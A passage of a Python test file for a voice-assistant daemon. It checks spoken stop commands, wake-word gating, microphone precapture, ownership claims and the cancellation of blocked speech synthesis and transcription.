    assert result.get("error") == "worker lost"
    assert result.get("fatal") is True


def speak_with_watch(monkeypatch, replies, *, watch_stop=True, config=None, play=None):
    """Speak three sentences while the fake microphone hears `replies` in order."""
    svc = make_service(monkeypatch)
    svc.config.update(config or {})
    replies = list(replies)
    captures = []
    first_played = threading.Event()

    def fake_record(cfg, cancel, log, external_stream=None):
        captures.append(dict(cfg))
        first_played.wait(2)
        if replies:
            return CaptureResult(audio=np.ones(1600, dtype=np.float32), duration_ms=900, voiced_ms=400, peak=0.2)
        cancel.wait(2)
        return CaptureResult(cancelled=True, reason="cancelled")

    def fake_transcribe(audio, languages=None):
        return stt_result(replies.pop(0), {"language": "en"})

    def fake_play(samples, sr, cfg, hush, log, *, on_fallback=None):
        first_played.set()
        hush.wait(0.3)

    monkeypatch.setattr(service_mod.audio_io, "record_utterance", fake_record)
    monkeypatch.setattr(service_mod.audio_io, "play_audio", play or fake_play)
    monkeypatch.setattr(svc.stt, "transcribe", fake_transcribe)
    monkeypatch.setattr(service_mod, "split_speech", lambda text: ["One.", "Two.", "Three."])
    result = svc.speak("One. Two. Three.", owner={"clientId": "a", "generation": 1}, watch_stop=watch_stop)
    assert svc.speaking is False
    assert not [t for t in threading.enumerate() if t.name == "voice-stop-watch"]
    return result, captures


@pytest.mark.parametrize(("phrase", "explicit"), [("Stop.", False), ("Be quiet.", False), ("Stop voice mode.", True)])
def test_a_stop_command_ends_the_answer_that_is_playing(monkeypatch, phrase, explicit):
    result, captures = speak_with_watch(monkeypatch, ["what about the server", phrase])
    assert result["interrupted"] is True
    assert result["spoken_chunks"] < 3
    assert (result["command"], result["command_explicit"], result["command_language"]) == ("stop", explicit, "en")
    assert captures[0]["silenceMs"] == 400


def test_other_speech_never_interrupts_an_answer(monkeypatch):
    result, _captures = speak_with_watch(monkeypatch, ["Stop the server.", "yes"])
    assert result["interrupted"] is False
    assert result["spoken_chunks"] == 3
    assert "command" not in result


@pytest.mark.parametrize("options", [{"watch_stop": False}, {"config": {"stopWhileSpeaking": False}}])
def test_the_microphone_stays_closed_during_speech_unless_asked(monkeypatch, options):
    result, captures = speak_with_watch(monkeypatch, ["Stop."], **options)
    assert captures == []
    assert result["spoken_chunks"] == 3


def test_output_fallback_cancels_the_stop_watch_before_playback(monkeypatch):
    svc = make_service(monkeypatch)
    svc.config.update({"outputDevice": "Pinned DAC", "audioSetup": "headphones", "stopWhileSpeaking": True})
    capture_started = threading.Event()
    cancelled = threading.Event()

    def fake_record(cfg, cancel, log, external_stream=None):
        capture_started.set()
        if cancel.wait(2):
            cancelled.set()
            return CaptureResult(cancelled=True, reason="cancelled")
        return CaptureResult(audio=np.ones(1600, dtype=np.float32), duration_ms=900, voiced_ms=400, peak=0.2)

    def fake_play(samples, sr, cfg, hush, log, *, on_fallback=None):
        assert "_on_output_fallback" not in cfg
        assert callable(on_fallback)
        on_fallback()
        assert cancelled.wait(2)
        return {"device": "Default Output", "fallback": True, "warning": "using default", "blocks": 1}

    monkeypatch.setattr(service_mod.audio_io, "record_utterance", fake_record)
    monkeypatch.setattr(service_mod.audio_io, "play_audio", fake_play)
    result = svc.speak(
        "The answer must not be mistaken for a stop command.",
        owner={"clientId": "fallback", "generation": 1},
        watch_stop=True,
    )
    assert capture_started.is_set()
    assert cancelled.is_set()
    assert result["output_fallback"] is True
    assert "command" not in result
    assert not [thread for thread in threading.enumerate() if thread.name == "voice-stop-watch"]


def test_speakers_setup_waits_after_playback_before_hearing(monkeypatch):
    monkeypatch.setattr(service_mod.audio_io, "play_audio", lambda *_args, **_kwargs: {"device": "Speakers Test"})
    opened = []
    monkeypatch.setattr(
        service_mod.audio_io,
        "record_utterance",
        lambda cfg, cancel, log: opened.append(1) or CaptureResult(reason="no_speech_timeout"),
    )

    def record_waits(svc, answer=False):
        calls = []

        def fake_wait(timeout=None):
            calls.append(timeout)
            return answer

        svc.cancel_event.wait = fake_wait
        return calls

    owner = {"clientId": "a", "generation": 1}
    headphones = make_service(monkeypatch)
    headphones.speak("Hello.", language="en", owner=owner)
    headphone_waits = record_waits(headphones)
    headphones.listen(owner)
    assert headphone_waits == []
    assert opened == [1]

    speakers = make_service(monkeypatch)
    speakers.config["audioSetup"] = "speakers"
    speakers.speak("Hello.", language="en", owner=owner)
    speaker_waits = record_waits(speakers)
    speakers.listen(owner)
    assert len(speaker_waits) == 1
    assert 0.3 < speaker_waits[0] <= 0.4
    assert opened == [1, 1]

    cancelling = make_service(monkeypatch)
    cancelling.config["audioSetup"] = "speakers"
    cancelling.speak("Hello.", language="en", owner=owner)
    record_waits(cancelling, answer=True)
    result = cancelling.listen(owner)
    assert result["cancelled"] is True
    assert opened == [1, 1]


def test_speakers_setup_never_opens_the_microphone_during_an_answer(monkeypatch):
    result, captures = speak_with_watch(monkeypatch, ["Stop."], config={"audioSetup": "speakers"})
    assert captures == []
    assert result["spoken_chunks"] == 3
    assert "command" not in result


def test_auto_audio_setup_uses_the_detected_output_kind(monkeypatch):
    svc = make_service(monkeypatch)
    svc.config["audioSetup"] = "auto"
    svc.config["outputDevice"] = "Headset Earphone (Poly BT700)"
    seen = []

    def detect(device="default"):
        seen.append(device)
        return "headphones"

    monkeypatch.setattr(service_mod.audio_setup, "detect_output_setup", detect)
    assert svc.effective_audio_setup() == "headphones"
    assert seen == ["Headset Earphone (Poly BT700)"]

    monkeypatch.setattr(service_mod.audio_setup, "detect_output_setup", lambda device="default": "speakers")
    assert svc.effective_audio_setup() == "speakers"


def test_explicit_audio_setup_overrides_detection(monkeypatch):
    def fail_detection(device="default"):
        raise AssertionError("explicit audioSetup must not detect the output device")

    monkeypatch.setattr(service_mod.audio_setup, "detect_output_setup", fail_detection)
    svc = make_service(monkeypatch)
    for setting in ("headphones", "speakers"):
        svc.config["audioSetup"] = setting
        assert svc.effective_audio_setup() == setting


def test_auto_speakers_closes_the_stop_watch_and_auto_headphones_keeps_it(monkeypatch):
    monkeypatch.setattr(service_mod.audio_setup, "detect_output_setup", lambda device="default": "speakers")
    result, captures = speak_with_watch(monkeypatch, ["Stop."], config={"audioSetup": "auto"})
    assert captures == []
    assert result["spoken_chunks"] == 3
    assert "command" not in result

    monkeypatch.setattr(service_mod.audio_setup, "detect_output_setup", lambda device="default": "headphones")
    result, captures = speak_with_watch(monkeypatch, ["Stop."], config={"audioSetup": "auto"})
    assert captures != []
    assert result["interrupted"] is True
    assert result["command"] == "stop"


def test_wake_word_gates_commands_and_never_returns_the_phrase_as_text(monkeypatch):
    svc = make_service(monkeypatch)
    svc.config.update({"wakeWordEnabled": True, "wakeWord": "auto", "languages": ["fr", "en"]})
    monkeypatch.setattr(
        service_mod.audio_io,
        "record_utterance",
        lambda *args, **kwargs: CaptureResult(
            audio=np.ones(1600, dtype=np.float32), duration_ms=900, voiced_ms=400, peak=0.2
        ),
    )

    def listen_for(text):
        monkeypatch.setattr(svc.stt, "transcribe", lambda audio, languages=None: stt_result(text, {"language": "fr"}))
        return svc.listen({"clientId": "a", "generation": 1})

    owner = {"clientId": "a", "generation": 1}
    heard = listen_for("Noémie.")
    assert heard["text"] == "" and heard["dropped"] == "wake" and heard["wake"] is True
    command = listen_for("Lance les tests.")
    assert command["text"] == "Lance les tests." and command.get("wake") is None
    miss = listen_for("Bonjour.")
    assert miss["text"] == "" and miss["dropped"] == "wake_miss" and miss["wake"] is False
    combined = listen_for("Noémie, ouvre le fichier.")
    assert combined["text"] == "ouvre le fichier." and combined.get("wake") is None
    assert listen_for("Noémie")["wake"] is True

    # A new owner or a released voice run re-arms the wake word gate.
    assert svc.claim({**owner, "generation": 2})["claimed"] is True
    monkeypatch.setattr(svc.stt, "transcribe", lambda audio, languages=None: stt_result("Bonjour.", {"language": "fr"}))
    after_claim = svc.listen({**owner, "generation": 2})
    assert after_claim["text"] == "" and after_claim["dropped"] == "wake_miss"


def test_wake_word_preopens_command_capture_before_returning(monkeypatch):
    svc = make_service(monkeypatch)
    svc.config.update({"wakeWordEnabled": True, "wakeWord": "Noémie", "languages": ["fr"]})
    second_started = threading.Event()
    command_ready = threading.Event()
    calls = []

    def fake_record(cfg, cancel, log, start_timeout_s=60.0, external_stream=None):
        calls.append(start_timeout_s)
        if len(calls) == 1:
            return CaptureResult(audio=np.ones(1600, dtype=np.float32), duration_ms=900, voiced_ms=400, peak=0.2)
        assert len(calls) == 2
        second_started.set()
        command_ready.wait(2)
        return CaptureResult(audio=np.ones(1600, dtype=np.float32) * 2, duration_ms=900, voiced_ms=400, peak=0.4)

    replies = iter(["Noémie.", "ouvre le fichier"])
    monkeypatch.setattr(service_mod.audio_io, "record_utterance", fake_record)
    monkeypatch.setattr(
        svc.stt,
        "transcribe",
        lambda audio, languages=None: stt_result(next(replies), {"language": "fr"}),
    )
    owner = {"clientId": "a", "generation": 1}
    wake = svc.listen(owner)
    assert wake["wake"] is True
    assert second_started.is_set(), "command capture must open before the wake response returns"
    command_ready.set()
    command = svc.listen(owner)
    assert command["text"] == "ouvre le fichier"
    assert calls == [60.0, 15.0]
    svc.release(owner)


def test_open_wake_precapture_blocks_rescan(monkeypatch):
    svc = make_service(monkeypatch)
    svc.config.update({"wakeWordEnabled": True, "wakeWord": "Noémie", "languages": ["fr"]})
    rescans = []
    monkeypatch.setattr(service_mod.audio_io, "rescan_devices", lambda: rescans.append(1) or True, raising=False)
    monkeypatch.setattr(service_mod.audio_io, "list_devices", lambda: {"inputs": [], "outputs": []})
    started, command_ready = threading.Event(), threading.Event()
    calls = []

    def fake_record(cfg, cancel, log, start_timeout_s=60.0, external_stream=None):
        calls.append(start_timeout_s)
        if len(calls) == 1:
            return CaptureResult(audio=np.ones(1600, dtype=np.float32), duration_ms=900, voiced_ms=400, peak=0.2)
        started.set()
        command_ready.wait(2)
        return CaptureResult(cancelled=True, reason="cancelled")

    monkeypatch.setattr(service_mod.audio_io, "record_utterance", fake_record)
    monkeypatch.setattr(svc.stt, "transcribe", lambda audio, languages=None: stt_result("Bonjour.", {"language": "fr"}))
    owner = {"clientId": "a", "generation": 1}
    first = svc.listen(owner)
    assert first["dropped"] == "wake_miss"
    assert started.wait(2)
    rescans.clear()
    svc.devices()
    assert rescans == [], "an open precapture must block a device rescan"
    command_ready.set()
    second = svc.listen(owner)
    assert second["cancelled"] is True
    assert rescans == [], "the next listen must not rescan before it takes the precapture"
    assert calls == [60.0, 15.0]
    svc.release(owner)


def test_wake_gate_false_hears_an_answer_without_the_wake_phrase(monkeypatch):
    svc = make_service(monkeypatch)
    svc.config.update({"wakeWordEnabled": True, "wakeWord": "Noémie", "languages": ["fr", "en"]})
    monkeypatch.setattr(
        service_mod.audio_io,
        "record_utterance",
        lambda *args, **kwargs: CaptureResult(
            audio=np.ones(1600, dtype=np.float32), duration_ms=900, voiced_ms=400, peak=0.2
        ),
    )
    monkeypatch.setattr(svc.stt, "transcribe", lambda audio, languages=None: stt_result("Oui.", {"language": "fr"}))
    owner = {"clientId": "a", "generation": 1}
    ungated = svc.listen(owner, wake_gate=False)
    assert ungated["text"] == "Oui." and ungated.get("wake") is None
    assert svc.listen(owner)["dropped"] == "wake_miss"


def test_release_during_transcription_never_opens_a_wake_precapture(monkeypatch):
    svc = make_service(monkeypatch)
    svc.config.update({"wakeWordEnabled": True, "wakeWord": "Noémie", "languages": ["fr"]})
    owner = {"clientId": "a", "generation": 1}
    cancel_seen = threading.Event()
    calls = []

    def fake_record(cfg, cancel, log, start_timeout_s=60.0, external_stream=None):
        calls.append(start_timeout_s)
        if len(calls) == 1:
            return CaptureResult(audio=np.ones(1600, dtype=np.float32), duration_ms=900, voiced_ms=400, peak=0.2)
        cancel.wait(2)
        cancel_seen.set()
        return CaptureResult(cancelled=True, reason="cancelled")

    monkeypatch.setattr(service_mod.audio_io, "record_utterance", fake_record)

    def transcribe(audio, languages=None):
        svc.release(owner)
        return stt_result("Noémie, ouvre le fichier", {"language": "fr"})

    monkeypatch.setattr(svc.stt, "transcribe", transcribe)
    result = svc.listen(owner)
    assert result["cancelled"] is True
    assert svc.wake_gate.is_open is False
    assert cancel_seen.wait(2)


def test_release_before_the_precapture_starts_never_leaves_the_microphone_open(monkeypatch):
    svc = make_service(monkeypatch)
    svc.config.update({"wakeWordEnabled": True, "wakeWord": "Noémie", "languages": ["fr"]})
    owner = {"clientId": "a", "generation": 1}
    cancel_seen = threading.Event()
    calls = []

    class ReleasingResult(CaptureResult):
        def __init__(self, release):
            super().__init__(duration_ms=900, voiced_ms=400, peak=0.2)
            self._release = release
            self._released = False
            self._audio = np.ones(1600, dtype=np.float32)

        @property
        def audio(self):
            if not self._released:
                self._released = True
                self._release()
            return self._audio

        @audio.setter
        def audio(self, value):
            self._audio = value

    def fake_record(cfg, cancel, log, start_timeout_s=60.0, external_stream=None):
        calls.append(start_timeout_s)
        if len(calls) == 1:
            return ReleasingResult(lambda: svc.release(owner))
        cancel.wait(2)
        cancel_seen.set()
        return CaptureResult(cancelled=True, reason="cancelled")

    monkeypatch.setattr(service_mod.audio_io, "record_utterance", fake_record)
    monkeypatch.setattr(svc.stt, "transcribe", lambda audio, languages=None: stt_result("Bonjour.", {"language": "fr"}))
    result = svc.listen(owner)
    assert result["cancelled"] is True
    assert svc.wake_gate.is_open is False
    assert cancel_seen.wait(2)


def _listen_with_capture(svc, monkeypatch, owner, capture, text):
    calls = {"n": 0}

    def fake_record(*args, **kwargs):
        calls["n"] += 1
        return capture if calls["n"] == 1 else CaptureResult(cancelled=True, reason="cancelled")

    monkeypatch.setattr(service_mod.audio_io, "record_utterance", fake_record)
    monkeypatch.setattr(svc.stt, "transcribe", lambda audio, languages=None: stt_result(text, {"language": "fr"}))
    return svc.listen(owner)


def test_command_window_follows_speech_start_not_transcription_time(monkeypatch):
    svc = make_service(monkeypatch)
    svc.config.update({"wakeWordEnabled": True, "wakeWord": "Noémie", "languages": ["fr"]})
    owner = {"clientId": "a", "generation": 1}
    now = time.monotonic()
    # The wake deadline passed 6 s ago. The command speech began 2 s before it and lasted 16 s,
    # so transcription runs after the deadline but the speech itself started inside the window.
    svc.wake_gate._command_until = now - 6.0
    capture = CaptureResult(
        audio=np.ones(1600, dtype=np.float32),
        duration_ms=16000,
        voiced_ms=15000,
        peak=0.2,
        ended_at=now + 8.0,
    )
    heard = _listen_with_capture(svc, monkeypatch, owner, capture, "ouvre le fichier")
    assert heard["text"] == "ouvre le fichier" and heard.get("wake") is None
    svc.release(owner)


def test_a_dropped_result_keeps_the_command_window_open(monkeypatch):
    svc = make_service(monkeypatch)
    svc.config.update({"wakeWordEnabled": True, "wakeWord": "Noémie", "languages": ["fr"]})
    owner = {"clientId": "a", "generation": 1}
    now = time.monotonic()
    deadline = now + 10.0
    svc.wake_gate._command_until = deadline
    capture = CaptureResult(
        audio=np.ones(1600, dtype=np.float32), duration_ms=900, voiced_ms=400, peak=0.2, ended_at=now
    )
    heard = _listen_with_capture(svc, monkeypatch, owner, capture, "")
    assert heard["dropped"] == "empty"
    assert svc.wake_gate._command_until == deadline
    svc.release(owner)


def test_speech_that_starts_after_the_command_window_is_a_wake_miss(monkeypatch):
    svc = make_service(monkeypatch)
    svc.config.update({"wakeWordEnabled": True, "wakeWord": "Noémie", "languages": ["fr"]})
    owner = {"clientId": "a", "generation": 1}
    svc.wake_gate._command_until = time.monotonic() - 5.0
    capture = CaptureResult(
        audio=np.ones(1600, dtype=np.float32), duration_ms=900, voiced_ms=400, peak=0.2, ended_at=time.monotonic()
    )
    heard = _listen_with_capture(svc, monkeypatch, owner, capture, "Bonjour.")
    assert heard["dropped"] == "wake_miss" and heard["wake"] is False
    svc.release(owner)


def test_explicit_stop_needs_no_wake_phrase(monkeypatch):
    svc = make_service(monkeypatch)
    svc.config.update({"wakeWordEnabled": True, "wakeWord": "Noémie", "languages": ["fr"]})
    owner = {"clientId": "a", "generation": 1}
    capture = CaptureResult(audio=np.ones(1600, dtype=np.float32), duration_ms=900, voiced_ms=400, peak=0.2)
    explicit = _listen_with_capture(svc, monkeypatch, owner, capture, "Arrête le mode vocal.")
    assert explicit["command"] == "stop" and explicit["command_explicit"] is True
    bare = _listen_with_capture(svc, monkeypatch, owner, capture, "Arrête.")
    assert bare["text"] == "" and bare["dropped"] == "wake_miss"
    svc.release(owner)


def test_wake_word_disabled_keeps_ordinary_listening(monkeypatch):
    svc = make_service(monkeypatch)
    monkeypatch.setattr(
        service_mod.audio_io,
        "record_utterance",
        lambda *args, **kwargs: CaptureResult(
            audio=np.ones(1600, dtype=np.float32), duration_ms=900, voiced_ms=400, peak=0.2
        ),
    )
    monkeypatch.setattr(svc.stt, "transcribe", lambda audio, languages=None: stt_result("Noémie", {"language": "fr"}))
    result = svc.listen({"clientId": "a", "generation": 1})
    assert result["text"] == "Noémie"
    assert result.get("wake") is None


def test_a_microphone_failure_does_not_stop_the_answer(monkeypatch):
    svc = make_service(monkeypatch)
    monkeypatch.setattr(
        service_mod.audio_io, "record_utterance", lambda *args: CaptureResult(reason="device_error: no microphone")
    )
    monkeypatch.setattr(service_mod.audio_io, "play_audio", lambda *args, **kwargs: None)
    result = svc.speak("Hello there.", owner={"clientId": "a", "generation": 1}, watch_stop=True)
    assert "error" not in result and "command" not in result
    assert result["interrupted"] is False


def test_a_release_the_daemon_does_not_recognise_still_blocks_its_late_listen(monkeypatch):
    # A restarted daemon has no owner yet. The stop can arrive before the listen request it stops.
    svc = make_service(monkeypatch)
    opened = []

    def capture(*_args, **_kwargs):
        opened.append(True)
        return CaptureResult(reason="no_speech_timeout")

    monkeypatch.setattr(service_mod.audio_io, "record_utterance", capture)
    assert svc.release({"clientId": "a", "generation": 3})["ignored"] is True
    # An older release must not lower the mark.
    assert svc.release({"clientId": "a", "generation": 1})["ignored"] is True
    with pytest.raises(service_mod.ConflictError) as error:
        svc.listen({"clientId": "a", "generation": 3})
    assert error.value.code == "released"
    assert opened == []
    svc.listen({"clientId": "a", "generation": 4})
    assert opened == [True]


def test_a_release_during_a_pending_precapture_never_reopens_the_microphone(monkeypatch):
    svc = make_service(monkeypatch)
    svc.config["wakeWordEnabled"] = True
    owner = {"clientId": "a", "generation": 1}
    svc.claim(owner)
    opened = []
    recording = threading.Event()

    def capture(_cfg, cancel, *_args, **_kwargs):
        opened.append(cancel.is_set())
        recording.set()
        assert cancel.wait(5)
        return CaptureResult(cancelled=True, reason="cancelled")

    monkeypatch.setattr(service_mod.audio_io, "record_utterance", capture)
    svc.wake_gate.start(svc.config)
    assert recording.wait(2)
    with ThreadPoolExecutor(max_workers=1) as pool:
        future = pool.submit(svc.listen, owner)
        deadline = time.monotonic() + 2
        while svc.wake_gate.is_open and time.monotonic() < deadline:
            time.sleep(0.005)
        svc.release(owner)
        assert future.result(timeout=5)["cancelled"] is True
    assert opened == [False]


def test_a_cancel_while_the_precapture_thread_starts_does_not_fail(monkeypatch):
    svc = make_service(monkeypatch)
    cancelled = threading.Event()

    def capture(_cfg, cancel, *_args, **_kwargs):
        if cancel.wait(5):
            cancelled.set()
        return CaptureResult(cancelled=True, reason="cancelled")

    monkeypatch.setattr(service_mod.audio_io, "record_utterance", capture)
    real_start = threading.Thread.start
    errors = []
    callers = []

    def cancel():
        try:
            svc.wake_gate.cancel()
        except Exception as exc:
            errors.append(exc)

    def start(thread):
        if thread.name == "voice-wake-precapture":
            caller = threading.Thread(target=cancel, name="canceller")
            callers.append(caller)
            real_start(caller)
            caller.join(0.2)
        real_start(thread)

    monkeypatch.setattr(threading.Thread, "start", start)
    svc.wake_gate.start(svc.config)
    callers[0].join(3)
    assert errors == []
    assert cancelled.wait(2)
    assert svc.wake_gate.is_open is False


def test_claim_succeeds_quickly_while_synthesis_is_blocked(monkeypatch):
    svc = make_service(monkeypatch)
    started, release = threading.Event(), threading.Event()

    class BlockingTts(FakeTts):
        def synthesize(self, text, language=None, voice=None, speed=None):
            started.set()
            release.wait(5)
            return np.ones(160, dtype=np.float32), 16000

    svc.tts = BlockingTts()
    monkeypatch.setattr(service_mod.audio_io, "play_audio", lambda *args, **kwargs: None)
    first = {"clientId": "first", "generation": 1}
    second = {"clientId": "second", "generation": 1}
    result: dict[str, object] = {}
    thread = threading.Thread(
        target=lambda: result.setdefault("value", svc.speak("Bonjour le monde.", language="fr", owner=first)),
        daemon=True,
    )
    claim = None
    elapsed = 99.0
    try:
        thread.start()
        assert started.wait(2)
        begin = time.monotonic()
        try:
            claim = svc.claim(second)
        except Exception as exc:
            claim = exc
        elapsed = time.monotonic() - begin
    finally:
        release.set()
        thread.join(timeout=2)
    assert isinstance(claim, dict), claim
    assert claim["claimed"] is True and claim["took_over"] is True
    assert elapsed < 1.0


def test_claim_while_transcription_is_blocked_returns_taken_over_to_first_caller(monkeypatch):
    svc = make_service(monkeypatch)
    started, release = threading.Event(), threading.Event()

    class BlockingStt(FakeStt):
        def transcribe(self, audio, languages=None, language=None):
            started.set()
            release.wait(5)
            return stt_result("late transcript", {"language": "fr", "language_probability": 0.99})

    svc.stt = BlockingStt()
    monkeypatch.setattr(
        service_mod.audio_io,
        "record_utterance",
        lambda cfg, cancel, log, **kwargs: CaptureResult(
            audio=np.ones(1600, dtype=np.float32),
            duration_ms=1000,
            voiced_ms=1000,
            peak=0.2,
        ),
    )
    first = {"clientId": "first", "generation": 1}
    second = {"clientId": "second", "generation": 1}
    heard: dict[str, object] = {}
    thread = threading.Thread(target=lambda: heard.setdefault("value", svc.listen(first)), daemon=True)
    claim = None
    elapsed = 99.0
    try:
        thread.start()
        assert started.wait(2)
        begin = time.monotonic()
        try:
            claim = svc.claim(second)
        except Exception as exc:
            claim = exc
        elapsed = time.monotonic() - begin
    finally:
        release.set()
        thread.join(timeout=2)
    assert isinstance(claim, dict), claim
    assert claim["claimed"] is True and claim["took_over"] is True
    assert elapsed < 1.0
    assert heard["value"] == {"cancelled": True, "text": "", "taken_over": True}


def test_hush_ends_blocked_synthesis_quickly_and_marks_it_not_verbatim(monkeypatch):
    svc = make_service(monkeypatch)
    started, release = threading.Event(), threading.Event()

    class BlockingTts(FakeTts):
        def synthesize(self, text, language=None, voice=None, speed=None):
            started.set()
            release.wait(5)
            return np.ones(160, dtype=np.float32), 16000

    svc.tts = BlockingTts()
    monkeypatch.setattr(service_mod.audio_io, "play_audio", lambda *args, **kwargs: None)
    owner = {"clientId": "hush", "generation": 1}
    result: dict[str, object] = {}
    thread = threading.Thread(
        target=lambda: result.setdefault("value", svc.speak("Bonjour le monde.", language="fr", owner=owner)),
        daemon=True,
    )
    finished = False
    elapsed = 99.0
    try:
        thread.start()
        assert started.wait(2)
        begin = time.monotonic()
        assert svc.hush(owner)["hushed"] is True
        thread.join(timeout=1.0)
        finished = not thread.is_alive()
        elapsed = time.monotonic() - begin
    finally:
        release.set()
        thread.join(timeout=2)
    assert finished is True
    assert elapsed < 1.0
    payload = result["value"]
    assert payload["interrupted"] is True
    assert payload["verbatim"] is False


def test_late_synthesis_result_is_not_played_and_late_transcript_is_not_logged_or_returned(monkeypatch):
    svc = make_service(monkeypatch)
    started, release, returned = threading.Event(), threading.Event(), threading.Event()

    class LateTts(FakeTts):
        def synthesize(self, text, language=None, voice=None, speed=None):
            started.set()
            release.wait(5)
            returned.set()
            return np.ones(160, dtype=np.float32), 16000

    svc.tts = LateTts()
    played: list[int] = []
    monkeypatch.setattr(service_mod.audio_io, "play_audio", lambda *args, **kwargs: played.append(1))
    owner = {"clientId": "late", "generation": 1}
    result: dict[str, object] = {}
    thread = threading.Thread(
        target=lambda: result.setdefault("value", svc.speak("Bonjour le monde.", language="fr", owner=owner)),
        daemon=True,
    )
    finished = False
    try:
        thread.start()
        assert started.wait(2)
        assert svc.hush(owner)["hushed"] is True
        thread.join(timeout=1.0)
        finished = not thread.is_alive()
    finally:
        if not finished:
            release.set()
            thread.join(timeout=2)
    try:
        if finished:
            release.set()
            assert returned.wait(2)
            assert played == []
            assert svc._last_spoken_text is None
            assert "error" not in result["value"]
        assert finished is True
    finally:
        release.set()
        thread.join(timeout=2)

    svc2 = make_service(monkeypatch)
    records: list[str] = []
    handler = logging.Handler()
    handler.emit = lambda record: records.append(record.getMessage())
    svc2.logger.addHandler(handler)
    stt_started, stt_release, stt_returned = threading.Event(), threading.Event(), threading.Event()

    class LateStt(FakeStt):
        def transcribe(self, audio, languages=None, language=None):
            stt_started.set()
            stt_release.wait(5)
            stt_returned.set()
            return stt_result("LATE SECRET TRANSCRIPT", {"language": "fr", "language_probability": 0.99})

    svc2.stt = LateStt()
    monkeypatch.setattr(
        service_mod.audio_io,
        "record_utterance",
        lambda cfg, cancel, log, **kwargs: CaptureResult(
            audio=np.ones(1600, dtype=np.float32),
            duration_ms=1000,
            voiced_ms=1000,
            peak=0.2,
        ),
    )
    first = {"clientId": "late-a", "generation": 1}
    second = {"clientId": "late-b", "generation": 1}
    heard: dict[str, object] = {}
    listen_thread = threading.Thread(target=lambda: heard.setdefault("value", svc2.listen(first)), daemon=True)
    listen_finished = False
    try:
        listen_thread.start()
        assert stt_started.wait(2)
        assert svc2.claim(second)["claimed"] is True
        listen_thread.join(timeout=1.0)
        listen_finished = not listen_thread.is_alive()
    finally:
        if not listen_finished:
            stt_release.set()
            listen_thread.join(timeout=2)
    try:
        if listen_finished:
            stt_release.set()
            assert stt_returned.wait(2)
            assert heard["value"] == {"cancelled": True, "text": "", "taken_over": True}
            assert "LATE SECRET TRANSCRIPT" not in "\n".join(records)
            assert "LATE SECRET TRANSCRIPT" not in json.dumps(heard["value"])
        assert listen_finished is True
    finally:
        stt_release.set()
        listen_thread.join(timeout=2)


def test_isolated_tts_close_returns_quickly_while_a_call_is_blocked():
    from daemon.errors import InferenceWorkerError
    from daemon.inference_worker import IsolatedTtsEngine

    class BlockingTts(IsolatedTtsEngine):
        FACTORY = "tests.worker_children:BlockingSynthesizeRuntime"

    blocked = threading.Event()
    logs: list[str] = []

    def log(line: str) -> None:
        logs.append(line)
        if line == "synthesize-blocked":
            blocked.set()

    engine = BlockingTts(normalize_config({"languages": ["fr"], "speed": 1.0}), log)
    proc = None
    result: dict[str, object] = {}
    try:
        engine.load()
        proc = engine._worker._process
        assert proc is not None and proc.is_alive()

        def call() -> None:
            try:
                result["value"] = engine.synthesize("Bonjour.", language="fr", voice="noemie")
            except Exception as exc:
                result["error"] = exc

        thread = threading.Thread(target=call, daemon=True)
        thread.start()
        assert blocked.wait(5)
        begin = time.monotonic()
        engine.close()
        elapsed = time.monotonic() - begin
        thread.join(timeout=3)
        assert not thread.is_alive()
        assert elapsed < 10.0
        assert isinstance(result.get("error"), InferenceWorkerError)
        assert not proc.is_alive()
        assert engine._worker.pid is None
    finally:
        engine.close()


def test_two_real_child_syntheses_never_overlap_after_an_abandon(monkeypatch):
    import multiprocessing

    from daemon.inference_worker import IsolatedTtsEngine

    class GatedTts(IsolatedTtsEngine):
        FACTORY = "tests.worker_children:GatedSynthesizeRuntime"

    svc = make_service(monkeypatch)
    ctx = multiprocessing.get_context("spawn")
    gate = ctx.Event()
    logs: list[str] = []
    first_started = threading.Event()

    def log(line: str) -> None:
        logs.append(line)
        if line.startswith("start First."):
            first_started.set()

    cfg = {**normalize_config({"languages": ["fr"], "speed": 1.0}), "gate": gate}
    engine = GatedTts(cfg, log)
    owner = {"clientId": "overlap", "generation": 1}
    first_result: dict[str, object] = {}
    second_result: dict[str, object] = {}
    first_thread = threading.Thread(
        target=lambda: first_result.setdefault("value", svc.speak("First.", language="fr", owner=owner)),
        daemon=True,
    )
    second_thread = None
    try:
        engine.load()
        svc.tts = engine
        monkeypatch.setattr(service_mod.audio_io, "play_audio", lambda *args, **kwargs: None)
        first_thread.start()
        assert first_started.wait(5)
        assert svc.hush(owner)["hushed"] is True
        first_thread.join(timeout=1.0)
        first_finished = not first_thread.is_alive()
        if not first_finished:
            gate.set()
            first_thread.join(timeout=5)
        assert first_finished is True

        original_synth = engine.synthesize
        second_entered = threading.Event()

        def wrapped(text, language=None, voice=None, speed=None):
            if text == "Second.":
                second_entered.set()
            return original_synth(text, language=language, voice=voice, speed=speed)

        engine.synthesize = wrapped
        second_thread = threading.Thread(
            target=lambda: second_result.setdefault("value", svc.speak("Second.", language="fr", owner=owner)),
            daemon=True,
        )
        second_thread.start()
        assert second_entered.wait(2)
        assert not any(line.startswith("start Second.") for line in logs)
        gate.set()
        second_thread.join(timeout=5)
        assert not second_thread.is_alive()
        assert "error" not in second_result["value"]
        assert "overlap" not in logs
        sequence = [line for line in logs if line.startswith(("start ", "end "))]
        assert sequence == ["start First.", "end First.", "start Second.", "end Second."]
    finally:
        gate.set()
        first_thread.join(timeout=5)
        if second_thread is not None:
            second_thread.join(timeout=5)
        engine.close()
        svc.close()


def test_playback_error_does_not_wait_for_pending_synthesis(monkeypatch):
    svc = make_service(monkeypatch)
    first_chunk_done = threading.Event()
    second_started = threading.Event()
    release = threading.Event()
    second_done = threading.Event()
    play_raised = threading.Event()
    calls: list[str] = []

    class BlockingSecondTts(FakeTts):
        def synthesize(self, text, language=None, voice=None, speed=None):
            calls.append(text)
            if len(calls) >= 2:
                second_started.set()
                release.wait(5)
                second_done.set()
            else:
                first_chunk_done.set()
            return np.ones(160, dtype=np.float32), 16000

    svc.tts = BlockingSecondTts()
    monkeypatch.setattr(service_mod, "split_speech", lambda text: ["One.", "Two."])

    def failing_play(*args, **kwargs):
        assert second_started.wait(2)
        play_raised.set()
        raise RuntimeError("output device lost")

    monkeypatch.setattr(service_mod.audio_io, "play_audio", failing_play)
    first = {"clientId": "first", "generation": 1}
    second = {"clientId": "second", "generation": 1}
    result: dict[str, object] = {}
    thread = threading.Thread(
        target=lambda: result.setdefault("value", svc.speak("One. Two.", language="fr", owner=first)),
        daemon=True,
    )
    returned = False
    elapsed = 99.0
    claim = None
    claim_elapsed = 99.0
    try:
        thread.start()
